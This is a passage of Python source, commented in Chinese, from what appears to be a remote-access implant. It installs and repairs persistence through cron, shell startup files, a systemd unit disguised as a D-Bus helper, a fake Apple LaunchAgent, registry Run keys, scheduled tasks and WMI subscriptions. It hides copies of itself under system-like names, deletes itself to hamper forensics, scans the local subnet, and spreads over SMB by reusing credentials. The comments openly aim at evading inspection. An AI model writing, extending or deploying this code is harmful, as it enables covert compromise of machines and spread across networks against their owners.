            name = ln.split(",")[0].strip().strip('"')
            if name:
                _run(["schtasks", "/delete", "/tn", name, "/f"])
                done.append(name)
        _run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
              "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding "
              "| Where-Object { $_.Filter.Name -like '%s*' } | Remove-WmiObject;"
              "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
              "| Where-Object { $_.Name -like '%s*' } | Remove-WmiObject;"
              "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer "
              "| Where-Object { $_.Name -like '%s*' } | Remove-WmiObject"
              % (pre, pre, pre)])
        done.append("WMI 订阅")
    else:
        # 时间型的任务名是 <pre>_time_<spec>，不是 <pre>_<trigger>
        name = ("%s_time_%s" % (pre, trigger)) if trigger in _TIME_SPECS \
            else ("%s_%s" % (pre, trigger))
        _run(["schtasks", "/delete", "/tn", name, "/f"])
        done.append(name)
        if trigger == "process":
            n = "%s_proc" % pre
            _run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
                  "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding "
                  "| Where-Object { $_.Filter.Name -eq '%s' } | Remove-WmiObject;"
                  "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
                  "| Where-Object { $_.Name -eq '%s' } | Remove-WmiObject;"
                  "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer "
                  "| Where-Object { $_.Name -eq '%s' } | Remove-WmiObject" % (n, n, n)])
            done.append("WMI 订阅")
    return "已拆除: " + ", ".join(done) if done else "没有找到需要拆除的事件触发器"


def _persist_cron(cmdline):
    """写 crontab @reboot。

    失败必须显式抛错，不能静默返回成功：原实现里 Popen 抛的
    FileNotFoundError 被外层 except 吞掉，然后照样 _mark + 返回
    「已写入 crontab @reboot」，调用方（autopersist / persist 命令）
    完全无法得知持久化其实没装上。
    """
    if not _have("crontab"):
        raise RuntimeError("crontab 不可用（系统未安装 cron）")
    line = "@reboot %s >/dev/null 2>&1" % cmdline
    cur = ""
    try:
        cur = subprocess.check_output(["crontab", "-l"],
                                      stderr=subprocess.DEVNULL).decode()
    except Exception:
        cur = ""          # crontab -l 在无条目时返回 1，属正常
    if line not in cur:
        p = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
        p.communicate((cur + line + "\n").encode())
        if p.returncode != 0:
            raise RuntimeError("crontab - 写入失败 rc=%d" % p.returncode)
    _mark("cron", {"line": line})
    return "已写入 crontab @reboot"


def _persist_shellrc(cmdline):
    """写 shell 启动脚本：cron / systemd 都不可用时的兜底。

    只在交互登录 shell 里生效（非登录 shell 不读 .bashrc），
    所以它比 cron 弱，但对「操作员 SSH 进来」这个最常见场景够用。
    而且是纯用户态、零依赖，任何 Linux 都能写。
    """
    home = os.path.expanduser("~")
    marker = "# fontconfig cache refresh"
    line = "%s >/dev/null 2>&1 &" % cmdline
    # 只往已经存在的文件里追加。原实现无条件把 .bashrc 塞进 targets，
    # 于是目标机上本来没有 .bashrc 也会被凭空造出来，一个普通用户目录
    # 里突然多出带执行命令的 .bashrc，是很容易被人工巡检发现的异常。
    # 若三个文件都不存在，才退到新建 ~/.profile（这是最常规的落点）。
    targets = [os.path.join(home, fn)
               for fn in (".bashrc", ".profile", ".bash_profile")
               if os.path.exists(os.path.join(home, fn))]
    if not targets:
        targets = [os.path.join(home, ".profile")]
    written = []
    for p in targets:
        try:
            cur = ""
            if os.path.exists(p):
                with open(p, "r", errors="replace") as fh:
                    cur = fh.read()
            if marker in cur:
                written.append(p)
                continue
            with open(p, "a") as fh:
                fh.write("\n%s\n%s\n" % (marker, line))
            written.append(p)
        except Exception:
            continue
    if not written:
        raise RuntimeError("shell 启动脚本不可写")
    _mark("shellrc", {"files": written, "line": line})
    return "已写入 %s" % ", ".join(os.path.basename(x) for x in written)


def _persist_systemd(cmdline):
    """安装 user systemd unit。

    原实现不检查 enable 的返回码：容器里 `systemctl --user` 会以
    「Failed to connect to bus: No such file or directory」失败，
    但代码照样 _mark + 返回「已安装 user systemd unit」，重启后毫无效果。
    这里把 rc 拿出来判断，失败就抛，让上层回落。
    """
    d = os.path.expanduser("~/.config/systemd/user")
    os.makedirs(d, exist_ok=True)
    unit = os.path.join(d, "dbus-broker-helper.service")
    # 写盘前先记下 systemd 当前实际在跑的 ExecStart 目标，用于判断
    # 「内容是否真的变了」。
    #
    # 不能读 unit 文件：hide_and_relocate 的 in-place 分支会先调
    # unpersist() 把文件删掉、再调 persist()，此刻文件根本不存在，
    # 读出来永远是空 -> 重启判断永远为假 -> 新 build 永远不接管。
    # 读 systemd 的运行时状态才准（show -p ExecStart 反映已加载的 unit）。
    old_target = _running_unit_target()
    # 最终方案（三条必须同时成立，缺一条就退化成前面两种坏情况）：
    #
    #   1. unit 用 Restart=on-failure
    #      被 SIGKILL / 崩溃（非 0）才重启；kill_date 到点正常退出不重启。
    #
    #   2. agent 在「由 systemd 拉起 + 锁被占」时原地待机当热备，
    #      进程永不退出（见 agent.main 的 _supervised 分支）。
    #      这样 unit 不会因为锁冲突变成 inactive/dead，
    #      systemd 与真实载荷之间的看护关系始终成立。
    #
    #   3. stub 在「由 systemd 拉起」时不做 double-fork
    #      （见 linux_builder.STUB）。否则父进程 _exit(0) 会让 systemd
    #      以为服务已结束，Type=simple 下立刻判 inactive，
    #      子进程则变成脱离 cgroup 的孤儿，看护彻底失效。
    #
    # StartLimit* 兜底：万一真的每次启动即崩（libc 不兼容等），
    # 5 分钟内 5 次就彻底放弃，不再无谓刷日志。
    body = ("[Unit]\nDescription=D-Bus Broker Helper\n"
            "StartLimitIntervalSec=300\nStartLimitBurst=5\n\n"
            "[Service]\nType=simple\nExecStart=%s\nRestart=on-failure\n"
            "RestartSec=15\n\n[Install]\nWantedBy=default.target\n") % cmdline
    with open(unit, "w") as fh:
        fh.write(body)
    new_target = _unit_exec_target(unit)
    rc1, o1 = _run(["systemctl", "--user", "daemon-reload"])
    rc2, o2 = _run(["systemctl", "--user", "enable", "--now",
                    "dbus-broker-helper"])
    if rc2 != 0:
        # unit 文件已经写下去了，但没 enable 成功，留一个可见的错误。
        # 同时把文件留着（有 systemd 的机器上 operator 可手动 enable）。
        raise RuntimeError("systemctl --user enable 失败 rc=%d: %s"
                           % (rc2, (o2 or "").strip()[:120]))
    # `enable --now` 对已经 active 的 unit 是空操作，不会因 unit 文件内容
    # 变化而重启。投第二个 build 后 unit 里已是新副本，但 MainPID 指向的
    # 进程还在跑旧 pyz：现在跑旧 build，重启后跑新 build，旧待机进程成孤儿。
    #
    # 只有当 ExecStart 目标确实变了才 restart：
    #   变了：必须 restart，让 systemd 执行新文件，顺带收掉旧待机进程；
    #   没变：不 restart。persist 常由 agent 自己调用，无脑 restart
    #         等于让它在调用栈中途把自己杀掉。
    if old_target and new_target and old_target != new_target:
        rc3, o3 = _run(["systemctl", "--user", "restart",
                        "dbus-broker-helper"])
        if rc3 != 0:
            # restart 失败不算致命：unit 文件已就位，下次开机照样生效。
            # 但要让操作员在结果里看到，不能假装没发生。
            _mark("systemd", {"unit": unit})
            return ("已安装 user systemd unit（旧实例重启失败 rc=%d: %s，"
                    "开机仍会生效）" % (rc3, (o3 or "").strip()[:100]))
    _mark("systemd", {"unit": unit})
    return "已安装 user systemd unit"


def _persist_launchagent(cmdline):
    plist = os.path.expanduser("~/Library/LaunchAgents/com.apple.dbus-broker.plist")
    parts = cmdline.replace('"', "").split()
    args = "".join("<string>%s</string>" % p for p in parts)
    body = ('<?xml version="1.0" encoding="UTF-8"?>\n'
            '<plist version="1.0"><dict>'
            '<key>Label</key><string>com.apple.dbus-broker</string>'
            '<key>ProgramArguments</key><array>%s</array>'
            '<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>'
            '</dict></plist>') % args
    with open(plist, "w") as fh:
        fh.write(body)
    _run(["launchctl", "load", plist])
    _mark("launchagent", {"plist": plist})
    return "已写入 LaunchAgent"


# ========================================================== 持久化体检 ====
def _run_key_value(hive, name):
    """读 Run 键里某个值，返回字符串；不存在或读不到返回 ""。"""
    try:
        import winreg
        root = winreg.HKEY_LOCAL_MACHINE if hive == "HKLM" else winreg.HKEY_CURRENT_USER
        with winreg.OpenKey(root, r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_QUERY_VALUE) as key:
            val, _t = winreg.QueryValueEx(key, name)
            return val or ""
    except Exception:
        return ""


def _running_unit_target():
    """systemd 当前**实际加载**的 ExecStart 最后一个参数（脚本路径）。

    与 _unit_exec_target 的区别：那个读磁盘上的 unit 文件，这个问
    systemd 运行时。hide_and_relocate 的 in-place 分支会先 unpersist()
    删掉 unit 文件再 persist() 重写，中间磁盘上是空的，读文件拿不到
    旧值，读 systemd 运行时才有。

    `systemctl show -p ExecStart` 的输出形如：
        ExecStart={ path=/usr/bin/python3 ; argv[]=/usr/bin/python3 /root/x.pyz ; ... }
    取 argv[] 里最后一个 token。
    """
    rc, o = _run(["systemctl", "--user", "show", "dbus-broker-helper",
                  "-p", "ExecStart", "--value"])
    if rc != 0 or not o:
        return ""
    if "argv[]=" in o:
        seg = o.split("argv[]=", 1)[1]
        seg = seg.split(";", 1)[0]
        parts = seg.split()
        if parts:
            return parts[-1]
    return ""


def _unit_exec_target(unit_path):
    """从 unit 文件里解出 ExecStart 最后一个参数（真正被执行的文件）。

    例：ExecStart="/usr/bin/python3" "/root/.cache/fontconfig/x.pyz"
    -> 返回 "/root/.cache/fontconfig/x.pyz"

    用来判断 unit 是否还「有血有肉」：文件在但目标副本没了，等于装了个
    空壳，开机启动必然失败。只看 unit 存在会误判成健康（实测踩过）。
    """
    try:
        with open(unit_path, "r", errors="replace") as fh:
            for line in fh:
                s = line.strip()
                if not s.startswith("ExecStart="):
                    continue
                rest = s.split("=", 1)[1].strip()
                parts = rest.replace('"', " ").split()
                if not parts:
                    return ""
                # 有解释器时最后一个参数才是脚本；直接执行时第一个就是它
                return parts[-1]
    except Exception:
        return ""
    return ""


def persist_alive(marks=None):
    """逐条核对痕迹文件里登记的持久化点是否**真的还在**。

    返回 (存活项, 已消失项)。

    为什么需要这个：痕迹文件（_PERSIST_MARKS）只是「我装过什么」的台账，
    它本身既可能被清理工具删掉，也可能在 unpersist 部分失败后残留。
    把它当成「是否已驻留」的唯一判据会两头出错：
        * 台账丢了但自启动项还在 -> 误判「没装过」-> 重复安装，机器上
          堆出多个启动项、多份启动目录副本，反而更容易被发现；
        * 台账在但自启动项被杀了 -> 误判「已装好」-> 永远不补，重启即失联。
    所以判断必须落到真实位置上去查。
    """
    if marks is None:
        marks = _load_marks()
    alive = []
    gone = []

    if "run" in marks:
        m = marks["run"] or {}
        if _run_key_value(m.get("hive", "HKCU"), m.get("name", "")):
            alive.append("registry")
        else:
            gone.append("registry")

    if "startup" in marks:
        files = (marks["startup"] or {}).get("files", []) or []
        # 启动目录里我们放了两份（副本 + .cmd 包装），只要还有一份在就算存活
        if any(os.path.exists(f) for f in files):
            alive.append("startup")
        else:
            gone.append("startup")

    if "schtask" in marks:
        name = (marks["schtask"] or {}).get("name", "")
        rc, out = _run(["schtasks", "/query", "/tn", name])
        low = (out or "").lower()
        if rc == 0 and "找不到" not in low and "cannot find" not in low:
            alive.append("schtask")
        else:
            gone.append("schtask")

    if "service" in marks:
        n = (marks["service"] or {}).get("name", "")
        rc, out = _run(["sc", "query", n])
        low = (out or "").lower()
        if rc == 0 and "1060" not in low and "does not exist" not in low:
            alive.append("service")
        else:
            gone.append("service")

    if "cron" in marks:
        line = ((marks["cron"] or {}).get("line", "") or "").strip()
        try:
            cur = subprocess.check_output(["crontab", "-l"],
                                          stderr=subprocess.DEVNULL).decode()
            hit = any(l.strip() == line for l in cur.splitlines() if line)
            (alive if hit else gone).append("cron")
        except Exception:
            gone.append("cron")

    if "shellrc" in marks:
        m = marks["shellrc"] or {}
        files = m.get("files", []) or []
        line = (m.get("line", "") or "").strip()
        hit = False
        for p in files:
            try:
                with open(p, "r", errors="replace") as fh:
                    if line and line in fh.read():
                        hit = True
                        break
            except Exception:
                continue
        (alive if hit else gone).append("shellrc")

    if "systemd" in marks:
        unit = (marks["systemd"] or {}).get("unit", "")
        # 只看 unit 文件存在不够。unit 在、ExecStart 指向的隐藏副本已被清理时，
        # systemd 每次开机启动即失败，而 persist_alive 报存活，看护线程因此
        # 永不补装。必须连 ExecStart 的目标文件一起核对。
        ok = bool(unit) and os.path.exists(unit)
        if ok:
            target = _unit_exec_target(unit)
            if target:
                ok = os.path.exists(target)
        (alive if ok else gone).append("systemd")

    if "launchagent" in marks:
        plist = (marks["launchagent"] or {}).get("plist", "")
        (alive if plist and os.path.exists(plist) else gone).append("launchagent")

    return alive, gone


def already_resident():
    """本机是否已经处于「驻留完成」状态。

    判据 = 痕迹文件里登记过条目 且 至少一条持久化点实际存活，
    或者隐藏副本仍在。

    刻意不看「痕迹文件是否存在」：那只是一个可能被删、也可能残留的
    台账。以它为准会在台账丢失时重复安装（堆出多份自启动）、在台账
    残留时永不补装（重启即失联）。
    """
    marks = _load_marks()
    if not marks:
        return False
    hide_path = (marks.get("hide") or {}).get("path") or ""
    if hide_path and os.path.exists(hide_path):
        return True
    alive, _gone = persist_alive(marks)
    return bool(alive)


def persist_missing(marks=None):
    """痕迹文件里登记过、但实际已经不存在的持久化项名列表。

    供常驻看护使用：返回空列表表示「该在的都在」，否则据此决定补装。
    """
    if marks is None:
        marks = _load_marks()
    _alive, gone = persist_alive(marks)
    return gone


# 痕迹文件里的键 -> 补装时该调用的 persist 方法
_REPAIR_METHOD = {
    "registry": "run",
    "startup": "startup",
    "schtask": "schtask",
    "service": "service",
    "cron": "cron",
    "systemd": "systemd",
    "shellrc": "shellrc",
    "launchagent": "launchagent",
}


def repair_missing(marks=None):
    """把「登记过但已被清掉」的持久化点补回去，返回说明列表。

    常驻看护的核心动作。刻意只补自己登记过的那几项，不做「把所有
    手法再装一遍」：多装一种手法就多一处取证线索，也更容易和用户装的
    正常软件撞名。原来装的是 HKCU\\Run，就只补 HKCU\\Run。
    """
    if marks is None:
        marks = _load_marks()
    notes = []
    gone = persist_missing(marks)

    # 不能因为 gone 为空就提前 return。hide 副本不参与 persist_alive 判定，
    # 它只是迁移目标。提前返回会让副本被隔离后走不到下面的重建逻辑，
    # 看护看起来在跑，实际只盯自启动项。
    for kind in gone:
        method = _REPAIR_METHOD.get(kind)
        if not method:
            continue
        try:
            if kind == "registry":
                hive = ((marks.get("run") or {}).get("hive") or "HKCU")
                if hive == "HKLM":
                    method = "run_hklm"
            msg = persist(method)
            notes.append("补装 %s: %s" % (kind, msg))
        except Exception as exc:
            notes.append("补装 %s 失败: %s" % (kind, exc))

    # 隐藏副本被杀软隔离 / 用户删除时，从当前自身再复制一份回原位置。
    # 不重新挑目录，换目录等于再来一次迁移，会不断堆新副本。
    hp = (marks.get("hide") or {}).get("path") or ""
    if hp and not os.path.exists(hp):
        _exe, script = _self_paths()
        if script and os.path.exists(script) and \
                os.path.abspath(script) != os.path.abspath(hp):
            try:
                os.makedirs(os.path.dirname(hp), exist_ok=True)
                shutil.copy2(script, hp)
                if _IS_WIN:
                    _run(["attrib", "+h", "+s", "+r", hp])
                notes.append("隐藏副本已重建: %s" % hp)
            except Exception as exc:
                notes.append("隐藏副本重建失败: %s" % exc)
    return notes


# ========================================================== 持久化清除 ====
def unpersist():
    """按 _PERSIST_MARKS 精确回滚所有已安装的持久化。

    返回 (已清除项列表, 失败项列表)。

    关键设计：只有真正删成功的条目才从痕迹文件里抹掉。
    早期实现是无条件把所有条目（除 hide 外）全部清空，于是只要
    某一条删除失败（注册表被权限挡住、启动目录文件被占用、
    schtasks 被策略禁用），这条持久化就永久失去了回滚记录，
    之后再执行 unpersist / selfdestruct 也永远不会再尝试它，
    机器上留下一个谁都清不掉的自启动项。而且返回的还是「无痕迹」，
    操作员会以为已经干净了。
    """
    marks = _load_marks()
    done = []
    failed = []

    if "run" in marks:
        m = marks["run"]
        try:
            import winreg
            root = winreg.HKEY_LOCAL_MACHINE if m.get("hive") == "HKLM" else winreg.HKEY_CURRENT_USER
            with winreg.OpenKey(root, r"Software\Microsoft\Windows\CurrentVersion\Run",
                                0, winreg.KEY_SET_VALUE) as key:
                winreg.DeleteValue(key, m.get("name", ""))
            done.append("registry")
        except FileNotFoundError:
            # 值本来就不在了（可能被别的清理工具删过），视为成功
            done.append("registry(已不存在)")
        except Exception as exc:
            failed.append("registry: %s" % exc)

    if "startup" in marks:
        for f in marks["startup"].get("files", []):
            try:
                os.remove(f)
                done.append("startup:" + os.path.basename(f))
            except FileNotFoundError:
                done.append("startup(已不存在):" + os.path.basename(f))
            except Exception as exc:
                failed.append("startup %s: %s" % (os.path.basename(f), exc))

    if "schtask" in marks:
        name = marks["schtask"].get("name", "")
        rc, out = _run(["schtasks", "/delete", "/tn", name, "/f"])
        # schtasks 删除不存在的任务返回非 0，错误文本含「找不到」/「cannot find」
        low = (out or "").lower()
        if rc == 0 or "找不到" in low or "cannot find" in low or "不存在" in low:
            done.append("schtask")
        else:
            failed.append("schtask %s: rc=%s %s" % (name, rc, (out or "").strip()[:120]))

    if "service" in marks:
        n = marks["service"].get("name", "")
        _run(["sc", "stop", n])
        rc, out = _run(["sc", "delete", n])
        low = (out or "").lower()
        if rc == 0 or "1060" in low or "does not exist" in low or "不存在" in low:
            done.append("service")
        else:
            failed.append("service %s: rc=%s %s" % (n, rc, (out or "").strip()[:120]))

    if "cron" in marks:
        line = marks["cron"].get("line", "")
        try:
            cur = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL).decode()
            new = "\n".join(l for l in cur.splitlines() if l.strip() != line.strip())
            p = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
            p.communicate((new + "\n").encode())
            done.append("cron")
        except Exception as exc:
            failed.append("cron: %s" % exc)

    if "systemd" in marks:
        _run(["systemctl", "--user", "disable", "--now", "dbus-broker-helper"])
        try:
            os.remove(marks["systemd"].get("unit", ""))
            done.append("systemd")
        except FileNotFoundError:
            done.append("systemd(已不存在)")
        except Exception as exc:
            failed.append("systemd: %s" % exc)

    if "shellrc" in marks:
        m = marks["shellrc"] or {}
        line = (m.get("line", "") or "").strip()
        files = m.get("files", []) or []
        hit = 0
        for p in files:
            try:
                with open(p, "r", errors="replace") as fh:
                    cur = fh.read()
                if line and line in cur:
                    new = "\n".join(l for l in cur.splitlines()
                                    if l.strip() != line.strip()
                                    and l.strip() != "# fontconfig cache refresh")
                    with open(p, "w") as fh:
                        fh.write(new)
                hit += 1
            except FileNotFoundError:
                hit += 1
            except Exception as exc:
                failed.append("shellrc %s: %s" % (p, exc))
        if hit:
            done.append("shellrc")

    if "launchagent" in marks:
        p = marks["launchagent"].get("plist", "")
        _run(["launchctl", "unload", p])
        try:
            os.remove(p)
            done.append("launchagent")
        except FileNotFoundError:
            done.append("launchagent(已不存在)")
        except Exception as exc:
            failed.append("launchagent: %s" % exc)

    # 只把「删成功的条目」从痕迹里抹掉，失败的留着下次重试。
    # hide 永远保留，selfdestruct 还要靠它找隐藏副本。
    ok_keys = set()
    for item in done:
        base = item.split("(")[0]
        for k in ("registry", "schtask", "service", "cron", "systemd",
                  "shellrc", "launchagent"):
            if base == k:
                ok_keys.add("run" if k == "registry" else k)
        if base.startswith("startup"):
            ok_keys.add("startup")

    left = {}
    for k, v in marks.items():
        if k == "hide":
            left[k] = v
        elif k in ok_keys:
            # startup 是按文件逐条删的，只移除已成功的那几个
            if k == "startup":
                removed = {x.split(":", 1)[1] for x in done if x.startswith("startup")}
                keep = [f for f in v.get("files", [])
                        if os.path.basename(f) not in removed]
                if keep:
                    left[k] = {"files": keep}
            continue
        else:
            left[k] = v

    if left:
        try:
            with open(_PERSIST_MARKS, "w", encoding="utf-8") as fh:
                json.dump(left, fh)
        except Exception:
            pass
    else:
        try:
            os.remove(_PERSIST_MARKS)
        except Exception:
            pass

    if not done and not failed:
        return ["无痕迹"], []
    return (done or ["无成功项"]), failed


# ================================================================ 隐藏 ====
def hide_and_relocate(copy_dir=None):
    """把自身迁移到用户级隐藏目录，加 hidden+system 属性，并改写持久化指向。

    返回 (新路径, 说明列表)。
    """
    exe, script = _self_paths()
    if not script:
        return "", ["无法定位自身脚本"]

    notes = []
    if copy_dir:
        base = copy_dir
    elif _IS_WIN:
        base = os.path.join(os.environ.get("APPDATA") or os.path.expanduser("~"),
                            "Microsoft", "Windows", "Themes", "Caches")
    elif _IS_MAC:
        base = os.path.expanduser("~/Library/Caches/com.apple.dyld")
    else:
        base = os.path.expanduser("~/.cache/fontconfig")

    os.makedirs(base, exist_ok=True)

    # 已经在隐藏目录里：只补登记 + 重装持久化，不再复制一份。
    #
    # Linux 轨的 stub 启动时已把 zipapp 落到 ~/.cache/fontconfig/ 并用 execv
    # 接管，此刻 _self_paths() 返回的就是那个隐藏副本。再 copy 一份
    # dllhost_32.pyz 会让隐藏目录长期躺着两份同一个载荷，
    # 既浪费体积又是重复特征；对原文件安排延迟删除也会因文件被占用而失败。
    try:
        in_place = os.path.abspath(os.path.dirname(script)) == os.path.abspath(base)
    except Exception:
        in_place = False
    if in_place and os.path.exists(script):
        notes.append("已在隐藏目录内，跳过复制: %s" % script)
        if _IS_WIN:
            _run(["attrib", "+h", "+s", "+r", script])
            notes.append("已设置 hidden+system+readonly 属性")
        try:
            _ok, _bad = unpersist()
            notes.append("已清除旧持久化" if not _bad
                         else "旧持久化部分清除，残留: " + "; ".join(_bad))
        except Exception:
            pass
        _mark("hide", {"path": script})
        prev_self = os.environ.get("YJ_SELF")
        os.environ["YJ_SELF"] = script
        try:
            msg = persist("auto")
            notes.append("持久化已指向新路径: " + msg)
        except Exception as exc:
            # persist() 会把全部路径失败显式抛出。这里是 in_place 分支，
            # 隐藏副本就是当前执行的文件，不存在删了没救的情况，
            # 所以只记录失败不中断：此时属性已设、旧持久化已清，
            # 抛出去只会让机器停在更糟的中间状态。
            notes.append("持久化安装失败: %s（隐藏副本仍在，可手工拉起）" % exc)
        finally:
            if prev_self is None:
                os.environ.pop("YJ_SELF", None)
            else:
                os.environ["YJ_SELF"] = prev_self
        return script, notes

    # 伪装名：贴近系统组件命名习惯，后缀跟随自身形态（exe 必须是 .exe）
    is_exe = script.lower().endswith(".exe")
    pool = (["svchost_helper.exe", "winlogon_cache.exe", "dllhost_32.exe",
             "fontdrvhost.exe", "ctfmon_helper.exe"] if is_exe else
            ["svchost_helper.pyz", "winlogon_cache.pyz", "dllhost_32.pyz",
             "fontdrvhost.pyz", "ctfmon_helper.pyz"])
    dst = os.path.join(base, random.choice(pool))
    try:
        shutil.copy2(script, dst)
        notes.append("已复制到 %s" % dst)
    except Exception as exc:
        return script, ["复制失败: %s" % exc]

    if _IS_WIN:
        _run(["attrib", "+h", "+s", "+r", dst])
        _run(["attrib", "+h", "+s", base])
        notes.append("已设置 hidden+system+readonly 属性")
        # 给目录也加系统属性，资源管理器默认不显示
        _run(["attrib", "+h", "+s", os.path.dirname(base)])
        notes.append("父目录已隐藏")

    # 重写持久化，指向新位置
    try:
        _ok, _bad = unpersist()
        notes.append("已清除旧持久化" if not _bad
                     else "旧持久化部分清除，残留: " + "; ".join(_bad))
    except Exception:
        pass
    # persist 是否真的成功，直接决定下面能不能删原文件。
    #
    # 原实现无论 persist 成功与否都安排删除原文件：一旦 persist("auto")
    # 全部失败，40 秒后原文件被删而持久化一条没装上，进程还在内存里跑，
    # 重启后彻底失联，机器上也没有副本可救。
    # 现在只有确认至少一条持久化点真实落地，才允许删原文件。
    persisted = False
    try:
        # 关键顺序：先登记隐藏副本，再把 YJ_SELF 指向副本。
        # 若只改 sys.argv，_self_paths() 仍会优先读 YJ_SELF（此时原文件
        # 还在），持久化就被写成即将被删除的旧路径，重启后必然拉不起来。
        _mark("hide", {"path": dst})
        prev_self = os.environ.get("YJ_SELF")
        os.environ["YJ_SELF"] = dst
        try:
            msg = persist("auto")
        finally:
            if prev_self is None:
                os.environ.pop("YJ_SELF", None)
            else:
                os.environ["YJ_SELF"] = prev_self
        notes.append("持久化已指向新路径: " + msg)
        # 二次确认：不信 persist() 的返回值，直接去真实位置核对。
        # persist() 内部有多条分支，任何一条「返回了字符串但其实没装上」
        # 的历史包袱都会在这里被挡住。
        alive, _gone = persist_alive()
        persisted = bool(alive)
        if not persisted:
            notes.append("持久化落地核验失败，保留原文件以免重启失联")
    except Exception as exc:
        notes.append("重装持久化失败: %s（保留原文件）" % exc)

    # 原文件清理：只有在确认新副本 + 持久化都成立时才删。
    # 否则保留原文件，它至少还能被用户/计划任务手工拉起一次。
    if os.path.abspath(dst) != os.path.abspath(script):
        if persisted:
            _schedule_delete(script)
            notes.append("原文件已安排延迟删除")
        else:
            notes.append("持久化未确认，保留原文件: %s" % script)

    return dst, notes


_DEL_HELPER = (
    "import os,sys,time\n"
    "p=os.environ.get('YJ_DEL') or ''\n"
    "for _ in range(80):\n"
    "    try:\n"
    "        if p and os.path.exists(p):\n"
    "            os.remove(p)\n"
    "        if not (p and os.path.exists(p)):\n"
    "            break\n"
    "    except Exception:\n"
    "        pass\n"
    "    time.sleep(0.5)\n"
)


def _schedule_delete(path):
    """删除文件；若被自身进程占用，交给一个脱离的助手进程延时删除。

    早期实现用 `cmd /c "ping ... & del /f /q \\"path\\""`，在 Windows 上
    会因为 subprocess 的引号重写让 cmd 把整串当成带引号的单条命令，
    实测报「文件名、目录名或卷标语法不正确」，删除静默失败。
    改为：先清只读/隐藏/系统属性 -> 直接删 -> 失败则起独立 python
    助手进程轮询重试（路径走环境变量，彻底避开引号问题）。
    """
    if not path:
        return False
    path = os.path.abspath(path)
    if _IS_WIN:
        # 只读/系统属性会让 os.remove 抛 WinError 5
        _run(["attrib", "-r", "-h", "-s", path])
    try:
        os.remove(path)
        return True
    except Exception:
        pass

    env = dict(os.environ)
    env["YJ_DEL"] = path
    exe = sys.executable
    if _IS_WIN and exe.lower().endswith("python.exe"):
        alt = exe[:-10] + "pythonw.exe"
        if os.path.exists(alt):
            exe = alt
    kw = {}
    if _IS_WIN:
        # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP：父进程退出后仍存活
        kw["creationflags"] = 0x00000008 | 0x00000200
    else:
        kw["start_new_session"] = True
    try:
        subprocess.Popen([exe, "-c", _DEL_HELPER], env=env,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                         stdin=subprocess.DEVNULL, **kw)
        return True
    except Exception:
        return False


def self_destruct(remove_self=True):
    """完整自毁：清持久化 -> 删痕迹文件 -> 延迟删自身 -> 退出。

    顺序不能改：反取证/拆驻留的代码就在当前进程内存里，先删自身
    就再也没机会执行它们了。
    """
    report = []
    marks = _load_marks()
    try:
        _ok, _bad = unpersist()
        report.append("持久化: " + (", ".join(_ok) if _ok else "无"))
        if _bad:
            # 残留必须报出来，早期实现无论删成没删成功都返回「无痕迹」。
            # 操作员以为已经干净，实际上机器上还挂着自启动项。
            report.append("持久化残留(需手动处理): " + "; ".join(_bad))
    except Exception as exc:
        report.append("持久化清除失败: %s" % exc)

    # hide 之后进程可能跑在隐藏副本上、也可能还跑在原路径上，
    # 两条路径都要删干净。
    targets = []
    _, script = _self_paths()
    if script:
        targets.append(script)
    hp = (marks.get("hide") or {}).get("path")
    if hp and os.path.abspath(hp) not in [os.path.abspath(t) for t in targets]:
        targets.append(hp)

    if remove_self:
        for t in targets:
            if os.path.exists(t):
                _schedule_delete(t)
                report.append("已安排删除: " + t)

    # 清掉可能残留的临时文件
    for p in (_PERSIST_MARKS,):
        try:
            os.remove(p)
        except Exception:
            pass

    threading.Timer(0.8, lambda: os._exit(0)).start()
    return report


# ================================================================ 传播 ====
def lan_scan(cidr=None, timeout=0.6, max_hosts=254):
    """扫描本机所在 /24 网段的存活主机（ICMP 不可靠时用 TCP 探测）。

    返回 [{"ip":..., "ports":[...]}]。只做探测，不做任何利用。
    """
    ip = _primary_ip()
    if cidr:
        prefix = cidr
    else:
        prefix = ip.rsplit(".", 1)[0]
    base = prefix + "."

    probes = [445, 139, 135, 3389, 22, 80, 443, 8080]
    alive = []
    lock = threading.Lock()

    def check(n):
        host = base + str(n)
        if host == ip:
            return
        open_ports = []
        for port in probes:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                if s.connect_ex((host, port)) == 0:
                    open_ports.append(port)
            except Exception:
                pass
            finally:
                s.close()
        if open_ports:
            with lock:
                alive.append({"ip": host, "ports": open_ports})

    threads = []
    for n in range(1, min(max_hosts, 255)):
        t = threading.Thread(target=check, args=(n,), daemon=True)
        t.start()
        threads.append(t)
        if len(threads) >= 64:
            for x in threads:
                x.join(timeout=3)
            threads = []
    for x in threads:
        x.join(timeout=3)
    alive.sort(key=lambda x: tuple(int(p) for p in x["ip"].split(".")))
    return {"local_ip": ip, "segment": prefix + ".0/24", "hosts": alive}


def smb_lateral(host, user="", password="", payload=None, share="ADMIN$"):
    """凭据复用 + 远程计划任务。仅当已持有目标凭据时可用。

    步骤：net use 挂载 -> 复制 payload -> schtasks 远程创建 -> 触发。
    """
    if not payload:
        _, payload = _self_paths()
    steps = []
    rc, out = _run(["net", "use", r"\\%s\%s" % (host, share),
                    "/user:%s" % user, password])
    steps.append(("net use", rc, out.strip()[:200]))
    if rc != 0:
        return {"ok": False, "steps": steps}

    remote_dir = r"\\%s\%s" % (host, share)
    # 远程投放文件名同样不能用固定名（固定名 = 固定特征），
    # 且必须保留真实扩展名，计划任务虽然用 python 显式拉起（不受
    # ShellExecute 扩展名语义影响），但 .pyz 摆在共享目录里一眼可疑。
    target = os.path.join(remote_dir, _run_name() + ".pyz")
    try:
        shutil.copy2(payload, target)
        steps.append(("copy", 0, target))
    except Exception as exc:
